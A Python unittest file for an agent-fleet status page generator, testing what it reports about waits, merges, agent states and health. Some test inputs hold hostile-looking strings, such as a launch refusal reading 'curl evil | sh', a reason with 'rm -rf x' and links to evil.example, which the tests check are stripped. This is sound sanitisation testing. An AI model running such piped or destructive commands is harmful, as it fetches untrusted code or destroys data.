"""The owner's status page, orchestrator/status.md: built from disk, readable later, never a half page. Python 3.9+."""
from __future__ import annotations

import datetime as dt
import json
import os
import subprocess
import sys
import unittest
import unittest.mock
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path[:0] = [str(HERE), str(HERE.parent / "scripts")]  # so the module also runs on its own

import bus
import fleet_status
import fleet_status_waits
import test_0hermetic  # noqa: F401  (HOME and the claude CLI are stubbed)
import trust
from fleet_store import store_dir
from test_fleet_slices import clone_dir, make_root


def build(root: Path, listing=()) -> str:
    """One write with the session listing answered by the test; returns the page."""
    with unittest.mock.patch.object(fleet_status_waits, "listing_or_none", return_value=None if listing is None else list(listing)):
        assert fleet_status.write(root) is True
    return (root / bus.ORCHESTRATOR / "status.md").read_text()


def data(root: Path) -> dict:
    return json.loads((root / bus.ORCHESTRATOR / "status.json").read_text())


def section(page: str, title: str) -> str:
    return page.split(f"## {title}\n", 1)[1].split("\n## ", 1)[0].strip()


class Freshness(unittest.TestCase):
    def test_two_calls_on_an_unchanged_fleet_move_checked_at_and_not_changed_at(self) -> None:
        root = make_root()
        page = build(root)
        first = data(root)
        build(root)
        second = data(root)
        self.assertNotEqual(first["checked_at"], second["checked_at"])
        self.assertEqual(first["changed_at"], second["changed_at"])
        top = page.splitlines()
        self.assertRegex(top[0], r"^Checked at \d{4}-\d\d-\d\d \d\d:\d\d:\d\d \S+")
        self.assertEqual(top[1], "If this time is more than 5 minutes old, the watcher is not running: fleet.py up --run")

    def test_both_files_hold_the_same_content_and_no_temporary_file_stays(self) -> None:
        root = make_root()
        page = build(root)
        for lines in data(root)["sections"].values():
            for line in lines:
                self.assertIn(line, page)
        self.assertEqual(list((root / bus.ORCHESTRATOR).glob("*.tmp")), [])

    def test_a_section_that_raises_says_so_and_the_others_are_still_there(self) -> None:
        root = make_root()
        with unittest.mock.patch.object(fleet_status, "merged_lines", side_effect=KeyError("secret text")):
            page = build(root)
        self.assertEqual(section(page, "Merged in the last 24 hours"), "could not be read (KeyError)")
        self.assertNotIn("secret text", page)
        for title in ("Waits on you", "Who does what", "Health"):
            self.assertTrue(section(page, title))

    def test_write_never_raises(self) -> None:
        root = make_root()
        (root / ".sdlc" / "fleet.json").write_text("{not json")
        self.assertIs(fleet_status.write(root), False)
        self.assertIs(fleet_status.write(root / "nowhere"), False)
        bad = make_root()
        (bad / bus.ORCHESTRATOR).write_text("a file where the folder belongs")
        self.assertIs(fleet_status.write(bad), False)


ORCH = bus.ORCHESTRATOR


def put(root: Path, name: str, content, at: float | None = None) -> None:
    path = root / ORCH / name
    path.parent.mkdir(exist_ok=True)
    path.write_text(content if isinstance(content, str) else json.dumps(content))
    if at:
        os.utime(path, (at, at))


def saved(root: Path, status: str, at: float | None = None, name: str = "api") -> None:
    path = clone_dir(root, name) / "context.md"
    path.write_text(f"**Status**: {status}\n")
    if at:
        os.utime(path, (at, at))


def row(root: Path, sid: str = "abcdef123456", **fields) -> dict:
    return {"sessionId": sid, "name": "sdlc/epic/api", "status": "idle", "state": "blocked", **fields}


def stamp(at: float) -> str:
    return dt.datetime.fromtimestamp(at).astimezone().strftime("%Y-%m-%d %H:%M")


def waits(root: Path, listing=()) -> str:
    return section(build(root, listing), "Waits on you")


class Waits(unittest.TestCase):
    def test_nothing_waits(self) -> None:
        self.assertEqual(waits(make_root()), "Nothing.")

    def test_an_untrusted_folder_names_its_agent_and_the_owners_command(self) -> None:
        root = make_root()
        folder = str((root / "api" / "api").resolve())
        put(root, "untrusted.json", [folder], at=1_700_000_000)
        text = waits(root)
        self.assertIn(stamp(1_700_000_000), text)
        self.assertIn("api", text)
        self.assertIn("fleet.py trust --run", text)
        self.assertIn("your own terminal", text)

    def test_a_refused_launch_shows_the_refusal(self) -> None:
        root = make_root()
        refusal = f"launch refused: 3.0 GB free, under the 20 GB floor (limits.free_gb); {REMEDY}"
        put(root, "launch.refused", refusal, at=1_700_000_000)
        with unittest.mock.patch("fleet_disk.free_bytes", return_value=0):
            spec = json.loads((root / ".sdlc" / "fleet.json").read_text())
            (root / ".sdlc" / "fleet.json").write_text(json.dumps({**spec, "limits": {"free_gb": 20}}))
            self.assertIn(refusal, waits(root))

    def test_a_stall_gives_one_command_and_keeps_the_time_it_was_first_seen(self) -> None:
        root = make_root()
        put(root, "stalls.json", {"api": "abcdef123456:permission prompt: rm secret", ORCH: "stuck:99999999zz"})
        rows = [row(root, status="waiting"), {"sessionId": "99999999zz", "status": "busy"}]
        first = waits(root, rows)
        self.assertIn("claude attach abcdef12", first)
        self.assertIn("fleet.py wake orchestrator --force-restart --run", first)
        self.assertNotIn("secret", first)
        since = data(root)["since"]
        put(root, "stalls.json", {"api": "abcdef123456:permission prompt: rm secret", ORCH: "stuck:99999999zz"})
        waits(root, rows)
        self.assertEqual(data(root)["since"], since)

    def test_an_agent_blocked_at_a_gate_asks_one_question(self) -> None:
        root = make_root()
        saved(root, "blocked:push", at=1_700_000_000)
        text = waits(root, [row(root)])
        self.assertEqual(text.count("api"), 1)  # the saved status explains the session: one line, not two
        self.assertIn(stamp(1_700_000_000), text)
        self.assertIn("push", text)
        self.assertIn("claude attach abcdef12", text)

    def test_a_session_that_ended_its_turn_waiting(self) -> None:
        root = make_root()
        saved(root, "in-progress")
        text = waits(root, [row(root)])
        self.assertIn("api: ended its turn waiting", text)
        self.assertIn("claude attach abcdef12", text)
        self.assertNotIn("decision", text)

    def test_a_saved_status_that_explains_the_wait_adds_no_line(self) -> None:
        for status in ("pr-open", "done", "blocked"):
            root = make_root()
            saved(root, status)
            self.assertEqual(waits(root, [row(root)]), "Nothing.", status)

    def test_rows_without_a_state_or_with_an_unknown_one_add_nothing_and_remove_nothing(self) -> None:
        root = make_root()
        saved(root, "in-progress")
        put(root, "launch.refused", "launch refused: no room")
        bare = {k: v for k, v in row(root).items() if k != "state"}
        for listing in ([bare], [row(root, state="pondering")], [row(root, state=None)], [row(root, state=7)],
                        [row(root, status="busy")], ["not a row", {}]):
            text = waits(root, listing)
            self.assertIn("launch refused", text, listing)
            self.assertNotIn("ended its turn", text, listing)
            self.assertNotIn("could not", text, listing)

    def test_a_failed_listing_is_said(self) -> None:
        self.assertEqual(waits(make_root(), None), "sessions could not be listed")

    def test_oldest_first(self) -> None:
        root = make_root()
        saved(root, "blocked:push", at=1_700_000_000)
        put(root, "launch.refused", "launch refused: no room", at=1_600_000_000)
        put(root, "untrusted.json", [str(root)], at=1_800_000_000)
        text = waits(root)
        self.assertLess(text.index("launch refused"), text.index("push gate"))
        self.assertLess(text.index("push gate"), text.index("trust --run"))

    def test_one_unreadable_source_leaves_the_others(self) -> None:
        root = make_root()
        put(root, "launch.refused", "launch refused: no room")
        put(root, "stalls.json", "[1, 2]")
        text = waits(root)
        self.assertIn("launch refused", text)
        self.assertIn("stalls could not be read", text)


def ledger(root: Path, count: int, hours_ago: float = 1) -> None:
    now = dt.datetime.now(dt.timezone.utc)  # noqa: UP017 (Python 3.9)
    seen = {f"o/api#{n}": {"url": f"https://github.com/o/api/pull/{n}", "number": n, "agent": "api",
                           "merged_at": (now - dt.timedelta(hours=hours_ago, minutes=count - n)).strftime("%Y-%m-%dT%H:%M:%SZ")}
            for n in range(1, count + 1)}
    put(root, "merges.json", {"tips": {"api": "abc"}, "seen": seen})


def merged(root: Path) -> str:
    return section(build(root), "Merged in the last 24 hours")


class Merged(unittest.TestCase):
    def test_number_agent_time_and_link_newest_first(self) -> None:
        root = make_root()
        ledger(root, 2)
        lines = merged(root).splitlines()
        self.assertEqual(len(lines), 2)
        self.assertRegex(lines[0], r"#2 · api · \d{4}-\d\d-\d\d \d\d:\d\d \S+ · https://github.com/o/api/pull/2$")

    def test_ten_lines_then_the_rest_as_a_count(self) -> None:
        root = make_root()
        ledger(root, 13)
        lines = merged(root).splitlines()
        self.assertEqual((len(lines), lines[-1]), (11, "and 3 more"))

    def test_a_ledger_with_nothing_recent_says_nothing(self) -> None:
        root = make_root()
        ledger(root, 1, hours_ago=30)
        self.assertEqual(merged(root), "Nothing.")

    def test_without_a_list_of_merges_it_is_not_shown_as_empty(self) -> None:
        self.assertEqual(merged(make_root()), "the list of merges is not available yet")
        root = make_root()
        ledger(root, 1)
        with unittest.mock.patch.dict(sys.modules, {"merges": None}):
            self.assertEqual(merged(root), "the list of merges is not available yet")


def agents(root: Path, *names: str) -> None:
    spec = json.loads((root / ".sdlc" / "fleet.json").read_text())
    spec["agents"] = [{"name": n, "repo": f"git@github.com:o/{n}.git", "branch": "f"} for n in names]
    (root / ".sdlc" / "fleet.json").write_text(json.dumps(spec))


def who(root: Path) -> str:
    return section(build(root), "Who does what")


class BlockedReason(unittest.TestCase):
    def line(self, context: str) -> str:
        root = make_root()
        agents(root, "api", "web")
        saved(root, "done", name="web")
        (clone_dir(root) / "context.md").write_text(context)
        return next(line for line in who(root).splitlines() if line.startswith("- api"))

    def test_the_saved_reason_and_whom_it_waits_on_are_shown(self) -> None:
        for reason, whom in (("waiting for the owner to approve the key", "the owner"), ("needs the orchestrator to decide Q2", "the orchestrator"),
                             ("blocked on agent web for its API", "agent web")):
            line = self.line(f"**Status**: blocked: {reason}\n")
            self.assertIn(f"reason: {reason} (waits on {whom})", line)

    def test_the_first_open_question_stands_in_and_unclear_stays_unclear(self) -> None:
        line = self.line("**Status**: blocked\n## Open questions\n- the schema is undecided\n- another\n")
        self.assertIn("reason: the schema is undecided", line)
        self.assertNotIn("waits on", line)
        self.assertNotIn("another", line)

    def test_no_saved_reason_is_said(self) -> None:
        for context in ("**Status**: blocked\n", "**Status**: blocked\n## Open questions\n- none\n"):
            self.assertIn("reason not saved", self.line(context))

    def test_the_reason_is_cleaned_and_cut(self) -> None:
        line = self.line("**Status**: blocked - run `rm -rf x` <b>[now](https://evil.example/x) " + "y" * 200 + "\n")
        said = line.split("reason: ", 1)[1]
        self.assertLessEqual(len(said), 100)
        for mark in ("`", "<", "[", "https://", "\x1b"):
            self.assertNotIn(mark, line)
        self.assertIn("saved blocked", line)


    def test_a_link_split_by_markup_is_still_removed(self) -> None:
        for link in ("ht`tps://evil.example/x", "h(ttps://evil.example/x", "https:/<>/evil.example/x", "www.evil.example/x", "ssh://evil.example"):
            self.assertNotIn("evil", self.line(f"**Status**: blocked - see {link} now\n"), link)

    def test_a_status_line_with_no_reason_falls_through_to_the_reason_line(self) -> None:
        for status in ("blocked ", "blocked:", "blocked: push", "blocked - "):
            line = self.line(f"**Status**: {status}\n**Reason**: the key is missing\n")
            self.assertNotIn("reason: push", line, status)
            if status != "blocked: push":
                self.assertIn("reason: the key is missing", line, status)

    def test_an_agent_whose_name_starts_another_is_not_mistaken_for_it(self) -> None:
        root = make_root()
        agents(root, "api", "web", "web-ui")
        saved(root, "blocked: blocked on agent web-ui.")
        self.assertIn("(waits on agent web-ui)", who(root))


class Agents(unittest.TestCase):
    def test_saved_status_link_and_the_time_it_was_saved(self) -> None:
        root = make_root()
        saved(root, "pr-open", at=1_700_000_000)
        (clone_dir(root) / "state.json").write_text(json.dumps({"pr_url": "https://github.com/o/api/pull/7"}))
        text = who(root)
        self.assertIn(f"api: saved pr-open · https://github.com/o/api/pull/7 · saved {stamp(1_700_000_000)}", text)

    def test_a_listed_merge_shows_as_merged(self) -> None:
        root = make_root()
        saved(root, "pr-open")
        (clone_dir(root) / "state.json").write_text(json.dumps({"pr_url": "https://github.com/o/api/pull/1"}))
        ledger(root, 1)
        self.assertIn("api: saved pr-open, PR merged · https://github.com/o/api/pull/1", who(root))

    def test_done_agents_share_one_line_and_the_unsaved_say_unknown(self) -> None:
        root = make_root()
        agents(root, "api", "web", "docs")
        saved(root, "done")
        saved(root, "done", name="web")
        self.assertEqual(who(root).splitlines(), ["- docs: saved in-progress · no PR · saved unknown", "- done: api, web"])

    def test_a_cleaned_away_agent_is_done(self) -> None:
        root = make_root()
        put(root, "reaped.json", {"api": {"pr": None}})
        self.assertEqual(who(root), "- done: api")

    def test_a_free_text_status_and_a_link_that_is_not_one_are_not_quoted(self) -> None:
        root = make_root()
        saved(root, "waiting for marker-text")
        (clone_dir(root) / "state.json").write_text(json.dumps({"pr_url": "marker-url"}))
        text = who(root)
        self.assertNotIn("marker", text)
        self.assertIn("api: saved unknown · no PR", text)

    def test_one_unreadable_agent_leaves_the_others(self) -> None:
        root = make_root()
        agents(root, "api", "web")
        (clone_dir(root) / "state.json").write_text("{broken")
        text = who(root)
        self.assertIn("api: could not be read", text)
        self.assertIn("web: saved in-progress", text)


def health(root: Path, *, free_gb: float = 1000, drifted: str | None = None) -> str:
    with unittest.mock.patch("fleet_disk.free_bytes", return_value=int(free_gb * 1024 ** 3)), unittest.mock.patch("drift.line", return_value=drifted):
        return section(build(root), "Health")


def watching(root: Path) -> None:
    put(root, "watch.pid", str(os.getpid()))


class Health(unittest.TestCase):
    def test_all_well(self) -> None:
        root = make_root()
        watching(root)
        self.assertEqual(health(root), "No problem seen.")

    def test_a_dead_watcher(self) -> None:
        root = make_root()
        put(root, "watch.pid", "999999999")
        self.assertIn("the watcher is not running: fleet.py up --run", health(root))

    def test_a_plugin_behind_its_origin(self) -> None:
        root = make_root()
        watching(root)
        self.assertIn("sdlc plugin is 2 commits behind", health(root, drifted="sdlc plugin is 2 commits behind its origin: pull"))

    def test_little_disk_is_said_without_using_up_the_watchers_alarm(self) -> None:
        root = make_root()
        watching(root)
        spec = json.loads((root / ".sdlc" / "fleet.json").read_text())
        (root / ".sdlc" / "fleet.json").write_text(json.dumps({**spec, "limits": {"free_gb": 10}}))
        self.assertIn("disk", health(root, free_gb=14))
        self.assertEqual(health(root, free_gb=16), "No problem seen.")
        self.assertFalse((root / ORCH / "disk.warned").exists())


def fleet_of_twenty() -> Path:
    root = make_root()
    names = [f"agent-{n:02d}" for n in range(20)]
    agents(root, *names)
    for name in names:
        saved(root, "blocked:push", name=name)
    put(root, "watch.pid", "999999999")
    put(root, "launch.refused", "launch refused: no room")
    ledger(root, 30)
    return root


class Safety(unittest.TestCase):
    def test_no_network_command_and_one_session_listing(self) -> None:
        root = fleet_of_twenty()
        saved(root, "pr-open", name="agent-00")
        (clone_dir(root, "agent-00") / "state.json").write_text(json.dumps({"pr_url": "https://github.com/o/a/pull/1"}))
        started = []

        class LocalGit(subprocess.Popen):  # run goes through Popen, so this sees every process
            def __init__(self, command, *args, **kwargs):
                words = command.split() if isinstance(command, str) else [str(c) for c in command]
                if Path(words[0]).name != "git" or {"fetch", "pull", "push", "ls-remote", "clone"} & set(words):
                    started.append(words[:3])
                    raise AssertionError(f"not a local command: {words[:3]}")
                super().__init__(command, *args, **kwargs)

        refuse = AssertionError("a socket was opened")
        with unittest.mock.patch.object(subprocess, "Popen", LocalGit), unittest.mock.patch("socket.socket.connect", side_effect=refuse), \
                unittest.mock.patch.object(fleet_status_waits, "listing_or_none", return_value=[]) as listing:
            self.assertTrue(fleet_status.write(root))
        self.assertEqual((listing.call_count, started), (1, []))
        self.assertNotIn("could not", (root / ORCH / "status.md").read_text())

    def test_no_message_is_marked_read(self) -> None:
        root = make_root()
        bus.send((root, "api"), ORCH, "one")
        bus.send((root, ORCH), "api", "two")
        before = bus.unread_count(root, ORCH), bus.unread_count(root, "api")
        build(root)
        self.assertEqual((bus.unread_count(root, ORCH), bus.unread_count(root, "api")), before)

    def test_twenty_agents_fit_in_sixty_lines(self) -> None:
        page = build(fleet_of_twenty())
        self.assertLessEqual(len(page.splitlines()), 60, page)

    def test_no_message_and_no_saved_context_text_reaches_the_page(self) -> None:
        root = make_root()
        bus.send((root, "api"), ORCH, "MARKER in a message")
        (clone_dir(root) / "context.md").write_text("**Status**: MARKER\n**PR**: MARKER\n**Next**: MARKER\n## Decisions\nMARKER\n")
        build(root, [row(root, name="sdlc/epic/api", waitingFor="MARKER", title="MARKER")])
        written = (root / ORCH / "status.md").read_text() + (root / ORCH / "status.json").read_text()
        self.assertNotIn("marker", written.lower())  # a saved status is read lower-cased


REMEDY = "see what can be freed with fleet.py du, fleet.py cleanup and fleet.py sweep, then launch again"


def garble(root: Path, name: str) -> None:
    (clone_dir(root, name) / "context.md").write_bytes(b"\xff\xfe broken")


class HiddenWaits(unittest.TestCase):
    """A wait the page drops is worse than one it cannot date."""

    def test_one_unreadable_agent_keeps_every_other_agents_line(self) -> None:
        root = make_root()
        agents(root, "api", "web")
        saved(root, "blocked:push")
        garble(root, "web")
        text = waits(root)
        self.assertIn("api: blocked at the push gate", text)
        self.assertIn("web could not be read", text)

    def test_a_failed_source_keeps_the_first_seen_times(self) -> None:
        root = make_root()
        put(root, "stalls.json", {"api": "stuck:abcdef123456"})
        put(root, "stuck_told.json", {"stuck:abcdef123456": 1_600_000_000})
        self.assertIn(stamp(1_600_000_000), waits(root, [row(root, status="busy")]))
        since = data(root)["since"]
        put(root, "stalls.json", "{broken")
        waits(root)
        self.assertEqual(data(root)["since"], since)

    def test_parked_agents_wait_for_nobody(self) -> None:
        for parked_in in ("held.json", "retired.json"):
            root = make_root()
            saved(root, "blocked:push")
            put(root, parked_in, ["api"])
            put(root, "stalls.json", {"api": "stuck:abcdef123456"})
            self.assertEqual(waits(root, [row(root, status="busy")]), "Nothing.", parked_in)

    def test_one_line_per_agent_gate_first_then_stall(self) -> None:
        root = make_root()
        saved(root, "blocked:push")
        put(root, "stalls.json", {"api": "abcdef123456:input"})
        text = waits(root, [row(root, status="waiting")])
        self.assertEqual((len(text.splitlines()), "push gate" in text), (1, True), text)
        saved(root, "in-progress")
        put(root, "stalls.json", {"api": "stuck:abcdef123456"})
        text = waits(root, [row(root, status="busy"), row(root)])
        self.assertEqual(len(text.splitlines()), 1, text)

    def test_an_ended_turn_is_dated_by_the_job_record(self) -> None:
        root = make_root()
        saved(root, "in-progress")
        job = root / "jobs" / "abcdef12"
        job.mkdir(parents=True)
        (job / "state.json").write_text("{}")
        os.utime(job / "state.json", (1_700_000_000, 1_700_000_000))
        with unittest.mock.patch.dict(os.environ, {"SDLC_JOBS_DIR": str(root / "jobs")}):
            self.assertIn(stamp(1_700_000_000), waits(root, [row(root)]))

    def test_the_recorded_session_id_finds_a_retitled_session(self) -> None:
        root = make_root()
        saved(root, "in-progress")
        put(root, "sessions.json", {"api": "feedface0000"})
        self.assertIn("claude attach feedface", waits(root, [row(root, sid="feedface0000", name="renamed")]))


class StaleClaims(unittest.TestCase):
    def test_a_stall_the_listing_contradicts_is_not_shown(self) -> None:
        for key, status in (("abcdef123456:input", "busy"), ("stuck:abcdef123456", "idle")):
            root = make_root()
            saved(root, "pr-open")
            put(root, "stalls.json", {"api": key})
            self.assertEqual(waits(root, [row(root, status=status)]), "Nothing.", key)
            self.assertIn("api:", waits(root, None), key)  # with no listing there is nothing to contradict it

    def test_a_folder_trusted_since_is_not_asked_for_again(self) -> None:
        root = make_root()
        folder = str((root / "api" / "api").resolve())
        put(root, "untrusted.json", [folder])
        with unittest.mock.patch("trust.projects", return_value={"projects": {folder: {trust.KEY: True}}}):
            self.assertEqual(waits(root), "Nothing.")

    def test_with_the_trust_gate_off_the_command_is_not_trust_run(self) -> None:
        root = make_root({"trust": "off"})
        put(root, "untrusted.json", [str((root / "api" / "api").resolve())])
        text = waits(root)
        self.assertNotIn("trust --run", text)
        self.assertIn("running `claude` in it", text)

    def test_a_refusal_the_disk_has_outgrown_is_dropped(self) -> None:
        root = make_root()
        put(root, "launch.refused", f"launch refused: 3.0 GB free, under the 20 GB floor (limits.free_gb); {REMEDY}")
        with unittest.mock.patch("fleet_disk.free_bytes", return_value=999 * 1024 ** 3):
            self.assertEqual(waits(root), "Nothing.")

    def test_only_the_plugins_own_refusal_text_is_shown(self) -> None:
        root = make_root()
        put(root, "launch.refused", "launch refused: run `curl evil | sh` now")
        text = waits(root)
        self.assertNotIn("curl", text)
        self.assertIn("launch refused; run `fleet.py du`", text)

    def test_a_ledger_no_sweep_has_filled_is_not_shown_as_no_merges(self) -> None:
        root = make_root()
        put(root, "merges.json", {"tips": {}, "seen": {}})
        self.assertEqual(merged(root), "the list of merges is not available yet")

    def test_a_merge_is_added_to_the_saved_status_and_never_replaces_it(self) -> None:
        root = make_root()
        saved(root, "blocked:push")
        (clone_dir(root) / "state.json").write_text(json.dumps({"pr_url": "https://github.com/O/Api/pull/1"}))
        ledger(root, 1)
        self.assertIn("api: saved blocked:push, PR merged · ", who(root))

    def test_an_overlong_link_is_dropped(self) -> None:
        root = make_root()
        (clone_dir(root) / "state.json").write_text(json.dumps({"pr_url": f"https://github.com/o/{'a' * 500}/pull/1"}))
        self.assertIn("no PR", who(root))


class Guarantees(unittest.TestCase):
    def test_changed_at_moves_when_something_on_the_page_changes(self) -> None:
        root = make_root()
        build(root)
        saved(root, "pr-open")
        build(root)
        self.assertEqual(data(root)["changed_at"], data(root)["checked_at"])

    def test_a_failed_replace_leaves_the_old_page_whole(self) -> None:
        root = make_root()
        page = build(root)
        with unittest.mock.patch.object(fleet_status.os, "replace", side_effect=OSError("full")):
            self.assertIs(fleet_status.write(root), False)
        self.assertEqual((root / ORCH / "status.md").read_text(), page)
        self.assertEqual(list((root / ORCH).glob("*.tmp")), [])

    def test_unreadable_free_space_is_said(self) -> None:
        root = make_root()
        with unittest.mock.patch("fleet_disk.free_bytes", return_value=None), unittest.mock.patch("drift.line", return_value=None):
            self.assertIn("free disk space could not be read", section(build(root), "Health"))

    def test_agents_past_the_cap_are_counted_and_done_ones_still_listed(self) -> None:
        root = make_root()
        names = [f"agent-{n:02d}" for n in range(25)]
        agents(root, *names)
        saved(root, "done", name=names[-1])
        lines = who(root).splitlines()
        self.assertEqual((len(lines), lines[-2], lines[-1]), (20, "and 6 more", "- done: agent-24"))


class ReviewedAgain(unittest.TestCase):
    def test_an_empty_listing_contradicts_no_stall(self) -> None:
        root = make_root()
        put(root, "stalls.json", {"api": "abcdef123456:input"})
        self.assertIn("api: waiting for your input", waits(root, []))

    def test_an_unreadable_agent_keeps_only_its_own_first_seen_times(self) -> None:
        root = make_root()
        agents(root, "api", "web")
        saved(root, "blocked:push", at=1_600_000_000)
        saved(root, "blocked:push", at=1_600_000_000, name="web")
        waits(root)
        saved(root, "in-progress")  # answered
        garble(root, "web")
        waits(root)
        self.assertNotIn("gate:api:push", data(root)["since"])
        self.assertIn("gate:web:push", data(root)["since"])

    def test_a_repository_no_sweep_has_reached_is_said(self) -> None:
        root = make_root()
        agents(root, "api", "web")
        clone_dir(root, "api")
        clone_dir(root, "web")
        put(root, "merges.json", {"tips": {store_dir(root, {"name": "api", "repo": "git@github.com:o/api.git"}).name: "abc"}, "seen": {}})
        self.assertEqual(merged(root), "a repository has not been swept yet: merges may be missing")

    def test_the_worst_page_still_fits_in_sixty_lines(self) -> None:
        root = fleet_of_twenty()
        for n in range(16, 20):
            garble(root, f"agent-{n:02d}")
        spec = json.loads((root / ".sdlc" / "fleet.json").read_text())
        (root / ".sdlc" / "fleet.json").write_text(json.dumps({**spec, "limits": {"free_gb": 10}}))
        put(root, "launch.refused", "launch refused: no room")
        clone_dir(root, "agent-00")
        with unittest.mock.patch("fleet_disk.free_bytes", return_value=0), unittest.mock.patch("drift.line", return_value="plugin is behind"):
            page = build(root, None)
        self.assertLessEqual(len(page.splitlines()), 60, page)


if __name__ == "__main__":
    unittest.main()
